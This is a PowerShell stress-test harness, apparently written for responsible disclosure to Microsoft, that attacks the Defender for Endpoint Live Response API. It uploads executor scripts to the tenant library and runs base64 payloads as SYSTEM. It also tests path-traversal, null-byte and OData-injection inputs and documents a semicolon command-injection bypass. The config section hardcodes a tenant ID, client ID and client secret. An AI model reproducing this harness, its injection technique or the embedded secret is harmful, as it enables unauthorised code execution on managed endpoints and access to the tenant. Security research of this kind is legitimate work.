#Requires -Version 5.1
<#
.SYNOPSIS
    MDE Live Response -- Ultimate Stress Test (Direct Execution + Sandbox Bypass)
.DESCRIPTION
    Production-ready harness: 14 sections, ~150 tests, autonomous Library upload.
      Section 0:  Preflight + auto-upload stubs to MDE Library
      Section 1:  Execution context baseline (3 tests)
      Section 2:  API surface - command type fuzzing (15 tests)
      Section 3:  Args parameter fuzzing (15 tests)
      Section 4:  Semicolon injection zero-upload chain (10 tests)
      Section 5:  Sandbox bypass confirmation (10 tests)
      Section 6:  DLL RE internals (15 tests)
      Section 7:  Advanced Hunting gap (4 tests, graceful skip if no AH token)
      Section 8:  Cross-machine validation (4 tests, graceful skip if offline)
      Section 9:  Execution environment integrity (13 tests)
      Section 10: Transcript RE & abuse (5 tests)
      Section 11: Execution methods - direct/in-process (20 tests)
      Section 12: REMOVED (indirect methods out of scope)
      Section 13: Multi-command & chain tests (8 tests)
      Section 14: Expansion targets F61-F68 (8 tests)

    OUT OF SCOPE: LSASS, credentials, C2, lateral movement, process injection.

    Proof format: every execution result contains whoami=nt authority\system + process tree.
    Authorized security research -- responsible disclosure to Microsoft MSRC.
    Researcher: Alex Kefallonitis (https://www.linkedin.com/in/alex-kefallonitis-3a8739a7/)
.NOTES
    Rate limit: 10 LR commands/min. ExecDelay=12s between tests.
    Run: powershell.exe -ExecutionPolicy Bypass -File "tests\ultimate_stress.ps1" -PrimaryTarget blackhat
#>
param(
    [string]$PrimaryTarget    = 'blackhat',
    [string]$SecondaryTarget1 = 'ws4',
    [string]$SecondaryTarget2 = 'fs1',
    [string]$ResultsDir       = "$PSScriptRoot\results",
    [string]$AHToken          = '',          # Optional: Bearer token for Advanced Hunting API
    [switch]$SkipSection7,                   # Skip AH gap tests
    [switch]$SkipSection8                    # Skip cross-machine tests
)

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# CONFIG
# ============================================================
$Script:TenantId     = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$Script:ClientId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$Script:ClientSecret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$Script:TokenUrl     = "https://login.microsoftonline.com/$Script:TenantId/oauth2/v2.0/token"
$Script:BaseUrl      = 'https://api.securitycenter.microsoft.com/api'
$Script:Scope        = 'https://api.securitycenter.microsoft.com/.default'
$Script:AHUrl        = 'https://api.securitycenter.microsoft.com/api/advancedqueries/run'
$Script:ExecDelay    = 20
$Script:PollInterval = 10
$Script:MaxPollTime  = 240
$Script:Token        = $null
$Script:TokenExpiry  = [datetime]::MinValue
$Script:Headers      = $null
$Script:Results      = [ordered]@{}
$Script:VehicleScript = $null  # Populated in Section 1 - existing Library .ps1

$Script:AtpBase   = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection'
$Script:Downloads = "$Script:AtpBase\Temp\Downloads"
$Script:DataColl  = "$Script:AtpBase\DataCollection"
$Script:ProofFile = 'C:\Windows\Temp\ultimate_stress_proof.txt'

Write-Host '============================================================'
Write-Host 'MDE LIVE RESPONSE -- ULTIMATE STRESS TEST'
Write-Host 'SCOPE: Direct Command Execution + Sandbox Bypass'
Write-Host ('START: {0}  Primary: {1}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $PrimaryTarget)
Write-Host '============================================================'

# ============================================================
# CORE HELPERS (from msrc_verify_v2 - battle-tested)
# ============================================================
function Get-Token {
    $body = @{
        grant_type    = 'client_credentials'
        client_id     = $Script:ClientId
        client_secret = $Script:ClientSecret
        scope         = $Script:Scope
    }
    $tok = Invoke-RestMethod -Uri $Script:TokenUrl -Method POST -Body $body
    $Script:Token      = $tok.access_token
    $Script:TokenExpiry = (Get-Date).AddMinutes(55)
    $Script:Headers    = @{ Authorization = "Bearer $($Script:Token)" }
    Write-Host ('[TOKEN] {0}' -f (Get-Date -Format 'HH:mm:ss'))
}

function Ensure-Token { if ((Get-Date) -gt $Script:TokenExpiry) { Get-Token } }

function B64 {
    param([string]$Code)
    [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Code))
}

function Get-MachineId {
    param([string]$Name)
    Ensure-Token
    $resp = Invoke-RestMethod -Uri "$Script:BaseUrl/machines" -Headers $Script:Headers
    $m = $resp.value | Where-Object { $_.computerDnsName -match $Name } | Select-Object -First 1
    if ($m) { Write-Host "[RESOLVED] $Name -> $($m.id)"; return $m.id }
    Write-Host "[WARN] Cannot resolve $Name"; return $null
}

function Submit-LR {
    param([string]$Mid, [array]$Commands, [string]$Comment = 'ultimate_stress')
    $body = @{ Commands = $Commands; Comment = $Comment } | ConvertTo-Json -Depth 10
    # Debug: show Args presence and body length
    $hasArgs = $body -match '"Args"'
    if ($Script:Results.Count -lt 15) { Write-Host "    [BODY] len=$($body.Length) hasArgs=$hasArgs" }
    $url  = "$Script:BaseUrl/machines/$Mid/runliveresponse"
    for ($a = 1; $a -le 5; $a++) {
        Ensure-Token
        try {
            $r = Invoke-RestMethod -Uri $url -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json'
            return @{ Success = $true; Response = $r; Error = $null }
        } catch {
            $eb = ''
            try {
                $s  = $_.Exception.Response.GetResponseStream()
                $rd = New-Object System.IO.StreamReader($s)
                $eb = $rd.ReadToEnd()
            } catch {}
            if ($eb -match 'ActiveRequestAlreadyExists') {
                try {
                    $acts = Invoke-RestMethod -Uri ("$Script:BaseUrl/machineactions?`$filter=machineId eq '$Mid' and (status eq 'InProgress' or status eq 'Pending')") -Headers $Script:Headers
                    foreach ($act in $acts.value) {
                        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($act.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"cancel"}' -ContentType 'application/json' | Out-Null } catch {}
                    }
                } catch {}
                Start-Sleep ([math]::Pow(2, $a) * 10)
            } elseif ($eb -match '429|TooManyRequests') { Start-Sleep 35 }
            elseif ($eb -match '401') { $Script:TokenExpiry = [datetime]::MinValue; Ensure-Token }
            else { return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$eb" } }
        }
    }
    return @{ Success = $false; Response = $null; Error = 'MAX_RETRIES' }
}

function Submit-LR-ApiOnly {
    param([string]$Mid, [string]$CommandType, [hashtable]$Params, [string]$Comment)
    Ensure-Token
    $paramArr = $Params.GetEnumerator() | ForEach-Object { @{key=$_.Key; value=$_.Value} }
    $cmd  = @{ type = $CommandType; params = @($paramArr) }
    $body = @{ Commands = @($cmd); Comment = $Comment } | ConvertTo-Json -Depth 10
    $url  = "$Script:BaseUrl/machines/$Mid/runliveresponse"
    try {
        $r = Invoke-RestMethod -Uri $url -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json'
        # Cancel immediately - we just want the HTTP status code
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($r.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"fuzz_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
        return @{ HttpStatus = 201; ActionId = $r.id; Error = $null }
    } catch {
        $code = [int]$_.Exception.Response.StatusCode
        $eb = ''
        try {
            $s  = $_.Exception.Response.GetResponseStream()
            $rd = New-Object System.IO.StreamReader($s)
            $eb = $rd.ReadToEnd()
        } catch {}
        return @{ HttpStatus = $code; ActionId = $null; Error = $eb }
    }
}

function Get-Output {
    param([string]$ActionId)
    Ensure-Token
    $deadline    = (Get-Date).AddSeconds($Script:MaxPollTime)
    $finalStatus = 'TIMEOUT'
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId" -Headers $Script:Headers
            if ($st.status -in @('Succeeded', 'Failed', 'Cancelled', 'TimeOut')) {
                $finalStatus = $st.status; break
            }
        } catch {
            if ($_.Exception.Message -match '401') { $Script:TokenExpiry = [datetime]::MinValue; Ensure-Token }
        }
        Start-Sleep $Script:PollInterval
    }
    $output = ''
    if ($finalStatus -in @('Succeeded', 'Failed')) {
        try {
            $dl  = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
            $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
            if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
            if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                $p      = $raw | ConvertFrom-Json
                $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                # Debug: log raw script_output length for truncation analysis
                Write-Host "    [RAW] script_output=$($p.script_output.Length)chars script_errors=$($p.script_errors.Length)chars exit=$($p.exit_code)"
            } else { $output = $raw }
        } catch { $output = "FETCH_ERR: $($_.Exception.Message)" }
    }
    return @{ Status = $finalStatus; Output = ($output -replace '\x00', '') }
}

function Run-RunScript {
    param(
        [string]$Id,
        [string]$Mid,
        [string]$ScriptName,
        [string]$ScriptArgs = '',
        [string]$ValidatePattern = '',
        [string]$FailPattern     = ''
    )
    Write-Host ('[TEST] {0} ...' -f $Id)
    Start-Sleep $Script:ExecDelay

    $paramArr = @(@{key='ScriptName';value=$ScriptName})
    if ($ScriptArgs) { $paramArr += @{key='Args';value=$ScriptArgs} }

    $cmd    = @{ type = 'RunScript'; params = $paramArr }
    $submit = Submit-LR -Mid $Mid -Commands @($cmd) -Comment $Id
    if (-not $submit.Success) {
        $Script:Results[$Id] = @{ Status = 'SUBMIT_FAIL'; Output = $submit.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  SUBMIT_FAIL: $($submit.Error)"
        return
    }

    $res = Get-Output -ActionId $submit.Response.id
    $fullOutput = $res.Output

    # TRANSCRIPT FALLBACK: For injection tests, script_output only captures the vehicle's
    # direct output. Injected commands (after ;) write to the transcript file.
    # If pattern doesn't match script_output, read the transcript via a follow-up B64 command.
    $ActionId = $submit.Response.id
    if ($ValidatePattern -and $fullOutput -notmatch $ValidatePattern -and
        $res.Status -in @('Succeeded','Failed') -and $Script:VehicleScript -eq 'executor_b64.ps1') {
        Write-Host '    [TRANSCRIPT_FALLBACK] Reading transcript by GUID for injection output...'
        Start-Sleep 8
        $trCode = @"
`$trDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
`$trFile = Join-Path `$trDir "PSScript_Transcript_{$ActionId}.txt"
if (Test-Path `$trFile) {
    `$content = Get-Content `$trFile -Raw -EA SilentlyContinue
    Write-Output "TRANSCRIPT_FILE=PSScript_Transcript_{$ActionId}.txt"
    Write-Output "TRANSCRIPT_SIZE=`$(`$content.Length)"
    `$lines = `$content -split "``n"
    `$payload = (`$lines | Select-Object -Skip 15) -join "``n"
    Write-Output `$payload.Substring(0, [Math]::Min(3000, `$payload.Length))
} else {
    Write-Output "TRANSCRIPT_GUID_NOT_FOUND=$ActionId"
    `$available = Get-ChildItem `$trDir -Filter '*.txt' -EA SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 5
    `$available | ForEach-Object { Write-Output "AVAILABLE=`$(`$_.Name)" }
}
"@
        $trB64 = B64 $trCode
        Start-Sleep $Script:ExecDelay
        $trParams = @(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=$trB64})
        $trCmd = @{ type = 'RunScript'; params = $trParams }
        $trSubmit = Submit-LR -Mid $Mid -Commands @($trCmd) -Comment "${Id}_transcript"
        if ($trSubmit.Success) {
            $trRes = Get-Output -ActionId $trSubmit.Response.id
            if ($trRes.Output -match $ValidatePattern) {
                $fullOutput = $trRes.Output
                Write-Host '    [TRANSCRIPT_FALLBACK] Found injection output in transcript'
            }
        }
    }

    $status = if ($ValidatePattern -and $fullOutput -match $ValidatePattern) { 'PASS' }
              elseif ($FailPattern -and $fullOutput -match $FailPattern) { 'FAIL_DETECTED' }
              elseif ($res.Status -eq 'TIMEOUT') { 'TIMEOUT' }
              elseif ($ValidatePattern) { 'FAIL_NO_MATCH' }
              else { $res.Status }

    $Script:Results[$Id] = @{ Status = $status; Output = $fullOutput.Substring(0, [Math]::Min(4000, $fullOutput.Length)); ActionStatus = $res.Status; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $status | $($fullOutput.Substring(0,[Math]::Min(200,$fullOutput.Length)))"
}

function Save-Results {
    param([string]$Suffix = '')
    $ts   = Get-Date -Format 'yyyyMMdd_HHmmss'
    $path = "$ResultsDir\ultimate_stress_${ts}${Suffix}.json"
    $Script:Results | ConvertTo-Json -Depth 10 | Out-File $path -Encoding UTF8
    Write-Host "[SAVED] $path"
    return $path
}

# ============================================================
# LIBRARY MANAGEMENT (auto-upload stubs)
# ============================================================
function Upload-LibraryFile {
    param(
        [string]$FilePath,
        [string]$Description = 'LaraC2 research stub',
        [bool]$HasParameters = $true,
        [bool]$OverrideIfExists = $false
    )
    Ensure-Token
    $fileName = [System.IO.Path]::GetFileName($FilePath)
    $fileContent = [System.IO.File]::ReadAllBytes($FilePath)
    $boundary = [System.Guid]::NewGuid().ToString()
    $LF = "`r`n"
    $bodyLines = @(
        "--$boundary",
        "Content-Disposition: form-data; name=`"file`"; filename=`"$fileName`"",
        "Content-Type: application/octet-stream",
        "",
        [System.Text.Encoding]::UTF8.GetString($fileContent),
        "--$boundary",
        "Content-Disposition: form-data; name=`"Description`"",
        "",
        $Description,
        "--$boundary",
        "Content-Disposition: form-data; name=`"HasParameters`"",
        "",
        $HasParameters.ToString().ToLower(),
        "--$boundary",
        "Content-Disposition: form-data; name=`"OverrideIfExists`"",
        "",
        $OverrideIfExists.ToString().ToLower(),
        "--$boundary--"
    )
    $body = $bodyLines -join $LF
    $url = "$Script:BaseUrl/libraryfiles"
    try {
        $resp = Invoke-WebRequest -Uri $url -Headers $Script:Headers -Method POST `
            -Body $body -ContentType "multipart/form-data; boundary=$boundary" -UseBasicParsing
        Write-Host "[UPLOAD] $fileName -> $([int]$resp.StatusCode)" -ForegroundColor Green
        return @{ http = [int]$resp.StatusCode; status = 'OK'; error = $null }
    } catch {
        $code = 0; $msg = $_.Exception.Message
        if ($_.Exception.Response) { $code = [int]$_.Exception.Response.StatusCode }
        if ($code -eq 409 -or $msg -match 'already exists') {
            Write-Host "[UPLOAD] $fileName already exists (409)" -ForegroundColor Yellow
            return @{ http = 409; status = 'EXISTS'; error = $null }
        }
        Write-Host "[UPLOAD] $fileName FAILED ($code): $msg" -ForegroundColor Red
        return @{ http = $code; status = 'FAIL'; error = $msg }
    }
}

function Ensure-Library {
    Write-Host '[SECTION 0] Preflight: Library auto-upload'
    $stubDir = Join-Path (Split-Path $PSScriptRoot -Parent) 'stubs'
    if (-not (Test-Path $stubDir)) { $stubDir = Join-Path $PSScriptRoot '..\stubs' }

    # 0.03 â€" Enumerate Library
    Ensure-Token
    try {
        $lib = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
        $existingNames = $lib.value | ForEach-Object { $_.fileName }
        $Script:Results['0.03_library_enum'] = @{ Status = 'PASS'; Output = "LIBRARY_FILES=$($lib.value.Count)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  [0.03] Library: $($lib.value.Count) files"
    } catch {
        $Script:Results['0.03_library_enum'] = @{ Status = 'FAIL'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  [0.03] Library enum FAILED"
        return
    }

    # 0.04-0.09 â€" Upload missing stubs
    $required = @(
        @{Id='0.04'; File='executor_b64.ps1';  Desc='B64 executor'},
        @{Id='0.05'; File='probe_context.ps1';  Desc='Context probe'},
        @{Id='0.06'; File='executor_raw.ps1';   Desc='Raw executor'},
        @{Id='0.07'; File='executor_cmd.ps1';   Desc='CMD executor'},
        @{Id='0.08'; File='clm_probe.ps1';      Desc='CLM probe'},
        @{Id='0.09'; File='diag_raw.ps1';       Desc='Diagnostic probe'},
        @{Id='0.10'; File='bare_vehicle.ps1';   Desc='Bare vehicle (no param block, for injection tests)'}
    )

    foreach ($stub in $required) {
        $testId = "$($stub.Id)_upload_$($stub.File -replace '\.ps1$','')"
        if ($stub.File -in $existingNames) {
            $Script:Results[$testId] = @{ Status = 'PASS'; Output = 'ALREADY_IN_LIBRARY'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
            Write-Host "  [$($stub.Id)] $($stub.File) already in Library"
        } else {
            $localPath = Join-Path $stubDir $stub.File
            if (Test-Path $localPath) {
                $r = Upload-LibraryFile -FilePath $localPath -Description $stub.Desc
                $Script:Results[$testId] = @{ Status = if ($r.status -in 'OK','EXISTS') {'PASS'} else {'FAIL'}; Output = "HTTP=$($r.http) STATUS=$($r.status)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
            } else {
                $Script:Results[$testId] = @{ Status = 'SKIP'; Output = "LOCAL_FILE_NOT_FOUND: $localPath"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
                Write-Host "  [$($stub.Id)] $($stub.File) not found locally at $localPath"
            }
        }
    }

    # Propagation wait
    Write-Host '  [0.10] Waiting 30s for Library propagation...'
    Start-Sleep 30

    # Select vehicles:
    # - B64Vehicle: executor_b64.ps1 for B64-encoded payload execution (Sections 11-14)
    # - InjectionVehicle: ANY .ps1 for semicolon injection (Sections 1, 3, 4)
    #   (executor_b64.ps1 consumes Args as B64, so injection pattern ; cmd # fails with it)
    # Re-enumerate after upload
    try {
        $lib2 = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
        $existingNames2 = $lib2.value | ForEach-Object { $_.fileName }
    } catch { $existingNames2 = $existingNames }

    # B64 vehicle = executor_b64.ps1 (for Sections 11-14 via Run-B64Test)
    $Script:VehicleScript = $null
    if ('executor_b64.ps1' -in $existingNames2) { $Script:VehicleScript = 'executor_b64.ps1' }
    elseif ('executor_raw.ps1' -in $existingNames2) { $Script:VehicleScript = 'executor_raw.ps1' }
    if (-not $Script:VehicleScript) {
        $fallback = $existingNames2 | Where-Object { $_ -match '\.ps1$' -and $_.Length -lt 80 } | Select-Object -First 1
        if ($fallback) { $Script:VehicleScript = $fallback }
    }

    # Injection vehicle = bare_vehicle.ps1 (NO param block)
    # CRITICAL: Scripts with param() blocks capture the entire Args string as a parameter,
    # preventing ; from acting as a statement separator. bare_vehicle.ps1 has no param(),
    # so Args goes directly to the command line and ; breaks out.
    # This is the root cause of F45: RunPsScript.dll concatenates Args unescaped.
    $Script:InjectionVehicle = $null
    if ('bare_vehicle.ps1' -in $existingNames2) { $Script:InjectionVehicle = 'bare_vehicle.ps1' }
    else {
        # Fallback: any .ps1 without param block, or any .ps1 at all
        $Script:InjectionVehicle = $Script:VehicleScript
    }

    # 0.10 â€" Verify propagation with B64 executor on target
    if ($Script:VehicleScript) {
        Write-Host "  [0.10] B64Vehicle: $Script:VehicleScript  InjectionVehicle: $Script:InjectionVehicle"
        Write-Host "  [0.10] Verifying B64 executor on $PrimaryTarget..."
        $preflight_b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "PREFLIGHT_OK=TRUE"; Write-Output "USER=$(whoami)"; Write-Output "PID=$PID"'))
        Write-Host "  [DEBUG] preflight_b64 length=$($preflight_b64.Length)"
        Run-RunScript -Id '0.10_propagation_verify' -Mid $MidPrimary -ScriptName $Script:VehicleScript `
            -ScriptArgs $preflight_b64 `
            -ValidatePattern 'PREFLIGHT_OK=TRUE|USER='
        if ($Script:Results['0.10_propagation_verify'].Status -ne 'PASS') {
            Write-Host '  [0.10] Retry after 60s...'
            Start-Sleep 60
            Run-RunScript -Id '0.10_propagation_verify' -Mid $MidPrimary -ScriptName $Script:VehicleScript `
                -ScriptArgs $preflight_b64 `
                -ValidatePattern 'PREFLIGHT_OK=TRUE|USER='
        }
    } else {
        Write-Host '  [WARN] No vehicle script available. Execution tests will SKIP.'
        $Script:Results['0.10_propagation_verify'] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "[VEHICLE] B64=$Script:VehicleScript  Injection=$Script:InjectionVehicle"
}

# Helper for B64 execution tests â€" passes B64-encoded payload directly as Args to executor_b64.ps1
function Run-B64Test {
    param(
        [string]$Id,
        [string]$Mid,
        [string]$Code,
        [string]$ValidatePattern,
        [string]$FindingId = ''
    )
    $b64 = B64 $Code
    Run-RunScript -Id $Id -Mid $Mid -ScriptName $Script:VehicleScript -ScriptArgs $b64 -ValidatePattern $ValidatePattern
}

# ============================================================
# INIT
# ============================================================
if (-not (Test-Path $ResultsDir)) { New-Item -ItemType Directory -Path $ResultsDir | Out-Null }
Get-Token
$MidPrimary = Get-MachineId -Name $PrimaryTarget
if (-not $MidPrimary) { Write-Error "Cannot resolve primary target '$PrimaryTarget'. Exiting."; exit 1 }

# 0.01 â€" Token
$Script:Results['0.01_auth_token'] = @{ Status = if ($Script:Token) {'PASS'} else {'FAIL'}; Timestamp = (Get-Date -Format 'HH:mm:ss') }
# 0.02 â€" Machine ID
$Script:Results['0.02_machine_id'] = @{ Status = 'PASS'; Output = "MID=$MidPrimary"; Timestamp = (Get-Date -Format 'HH:mm:ss') }

# Section 0: Auto-upload stubs + verify propagation
Ensure-Library

Write-Host ''

# ============================================================
# SECTION 1 â€" EXECUTION CONTEXT BASELINE
# ============================================================
Write-Host '============================================================'
Write-Host 'SECTION 1 â€" Execution Context Baseline'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 1.01 â€" whoami (must be nt authority\system)
    Run-B64Test -Id '1.01_whoami' -Mid $MidPrimary -ValidatePattern 'nt authority\\system|system' -Code 'Write-Output "USER=$(whoami)"'

    # 1.02 â€" Process tree (powershell â†' SenseIR â†' MsSense â†' services)
    Run-B64Test -Id '1.02_process_tree' -Mid $MidPrimary -ValidatePattern 'powershell|SenseIR' -Code 'Get-WmiObject Win32_Process | ForEach-Object { $p=$_; "PID=$($p.ProcessId) PPID=$($p.ParentProcessId) NAME=$($p.Name)" } | Select-String -Pattern "powershell|SenseIR|MsSense|services" | ForEach-Object { $_.Line }'

    # 1.03 â€" Session state (LanguageMode, ExecutionPolicy, privileges)
    Run-B64Test -Id '1.03_session_state' -Mid $MidPrimary -ValidatePattern 'LANGMODE=|EXECPOL=' -Code 'Write-Output "LANGMODE=$($ExecutionContext.SessionState.LanguageMode)"; Write-Output "EXECPOL=$(Get-ExecutionPolicy)"; $id=[Security.Principal.WindowsIdentity]::GetCurrent(); Write-Output "USER=$($id.Name)"; Write-Output "GROUPS_COUNT=$($id.Groups.Count)"'
} else {
    foreach ($t in @('1.01_whoami','1.02_process_tree','1.03_session_state')) {
        $Script:Results[$t] = @{ Status = 'SKIP_NO_VEHICLE'; Output = 'No .ps1 Library script found'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 2 â€" API SURFACE: COMMAND TYPE FUZZING
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 2 â€" API Surface: Command Type Fuzzing'
Write-Host '============================================================'

$fuzzTypes = @(
    @{Id='2.01_RunCommand';    Type='RunCommand';    Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.02_Run';           Type='Run';           Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.03_Shell';         Type='Shell';         Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.04_Execute';       Type='Execute';       Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.05_PowerShell';    Type='PowerShell';    Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.06_runscript_lc';  Type='runscript';     Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.07_RUNSCRIPT_uc';  Type='RUNSCRIPT';     Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.08_processes';     Type='processes';     Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.09_connections';   Type='connections';   Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.10_registry';      Type='registry';      Params=@{ScriptName='probe_context.ps1'}},
    @{Id='2.11_RunScript_OK';  Type='RunScript';     Params=@{ScriptName='probe_context.ps1'}}
)

foreach ($ft in $fuzzTypes) {
    Write-Host ('[TEST] {0} ...' -f $ft.Id)
    Start-Sleep $Script:ExecDelay
    $r = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType $ft.Type -Params $ft.Params -Comment $ft.Id
    # -ceq = case-SENSITIVE comparison (RunScript vs runscript vs RUNSCRIPT)
    $expected = if ($ft.Type -ceq 'RunScript') { 'ACCEPTED_201' } else { 'REJECTED_4xx' }
    $actual   = if ($r.HttpStatus -eq 201) { 'ACCEPTED_201' } else { "HTTP_$($r.HttpStatus)" }
    $status   = if (($ft.Type -ceq 'RunScript' -and $r.HttpStatus -eq 201) -or ($ft.Type -cne 'RunScript' -and $r.HttpStatus -ne 201)) { 'PASS' } else { 'FAIL' }
    $Script:Results[$ft.Id] = @{ Status = $status; HttpStatus = $r.HttpStatus; Expected = $expected; Actual = $actual; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $status | HTTP=$($r.HttpStatus) | Expected=$expected"
}

# 2.11 â€" ScriptName path traversal â†' expect HTTP 500
Write-Host '[TEST] 2.12_path_traversal ...'
Start-Sleep $Script:ExecDelay
$r = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='..\..\..\Windows\System32\cmd'} -Comment '2.12_path_traversal'
$Script:Results['2.12_path_traversal'] = @{ Status = if ($r.HttpStatus -eq 500) {'PASS'} elseif ($r.HttpStatus -in @(400,422)) {'BLOCKED_400'} else {'UNEXPECTED'}; HttpStatus = $r.HttpStatus; Note = 'HTTP 500 = server crash / DoS finding'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
Write-Host "  HTTP=$($r.HttpStatus) (500=DoS finding, 400=blocked)"

# 2.12 â€" Null byte in ScriptName â†' expect HTTP 500
Write-Host '[TEST] 2.13_null_byte ...'
Start-Sleep $Script:ExecDelay
$r = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName="probe`0context"} -Comment '2.13_null_byte'
$Script:Results['2.13_null_byte'] = @{ Status = if ($r.HttpStatus -eq 500) {'PASS'} elseif ($r.HttpStatus -in @(400,422)) {'BLOCKED_400'} else {'UNEXPECTED'}; HttpStatus = $r.HttpStatus; Note = 'HTTP 500 = server crash / DoS finding'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
Write-Host "  HTTP=$($r.HttpStatus)"

# 2.14 — Empty ScriptName
Write-Host '[TEST] 2.14_empty_scriptname ...'
Start-Sleep $Script:ExecDelay
$r214 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName=''} -Comment '2.14_empty'
$Script:Results['2.14_empty_scriptname'] = @{ Status = if ($r214.HttpStatus -eq 400) {'PASS'} else {"UNEXPECTED_$($r214.HttpStatus)"}; HttpStatus = $r214.HttpStatus; Timestamp = (Get-Date -Format 'HH:mm:ss') }
Write-Host "  HTTP=$($r214.HttpStatus)"

# 2.15 — OData filter injection
Write-Host '[TEST] 2.15_odata_injection ...'
Start-Sleep $Script:ExecDelay
Ensure-Token
try {
    $odataUrl = "$Script:BaseUrl/machineactions?`$filter=machineId eq '1' or 1 eq 1"
    $r215 = Invoke-RestMethod -Uri $odataUrl -Headers $Script:Headers -EA Stop
    $Script:Results['2.15_odata_injection'] = @{ Status = 'ODATA_ACCEPTED'; Output = "RESULTS=$($r215.value.Count)"; Note = 'OData injection may return unintended data'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
} catch {
    $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
    $Script:Results['2.15_odata_injection'] = @{ Status = if ($code -eq 400) {'BLOCKED'} else {"HTTP_$code"}; HttpStatus = $code; Timestamp = (Get-Date -Format 'HH:mm:ss') }
}
Write-Host "  $($Script:Results['2.15_odata_injection'].Status)"

# ============================================================
# SECTION 3 â€" ARGS PARAMETER FUZZING
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 3 â€" Args Parameter Fuzzing'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 3.01-3.11: Each test B64-encodes a payload that exercises the specific character
    Run-B64Test -Id '3.01_semicolon' -Mid $MidPrimary -ValidatePattern 'SEMI_PASS' -Code '$x = "SEMI;PASS"; Write-Output "SEMI_PASS=$x"'
    Run-B64Test -Id '3.02_pipe' -Mid $MidPrimary -ValidatePattern 'PIPE_PASS' -Code '"PIPE_INPUT" | ForEach-Object { Write-Output "PIPE_PASS=$_" }'
    Run-B64Test -Id '3.03_subexpr' -Mid $MidPrimary -ValidatePattern 'SUBEXPR_PASS' -Code '$r = "SUBEXPR_PASS=$(1+1)"; Write-Output $r'
    Run-B64Test -Id '3.04_variable' -Mid $MidPrimary -ValidatePattern 'VAR_PASS' -Code '$v="VAR_PASS"; Write-Output $v'
    Run-B64Test -Id '3.05_backtick' -Mid $MidPrimary -ValidatePattern 'tick|test|PASS' -Code 'Write-Output "tick`ntest BACKTICK_PASS"'
    Run-B64Test -Id '3.06_parens' -Mid $MidPrimary -ValidatePattern 'PAREN_PASS' -Code '$r = (Write-Output "PAREN_PASS"); Write-Output $r'
    Run-B64Test -Id '3.07_braces' -Mid $MidPrimary -ValidatePattern 'BRACE_PASS' -Code "& { Write-Output 'BRACE_PASS' }"
    Run-B64Test -Id '3.08_dquote' -Mid $MidPrimary -ValidatePattern 'DQUOTE_PASS' -Code 'Write-Output "DQUOTE_PASS"'
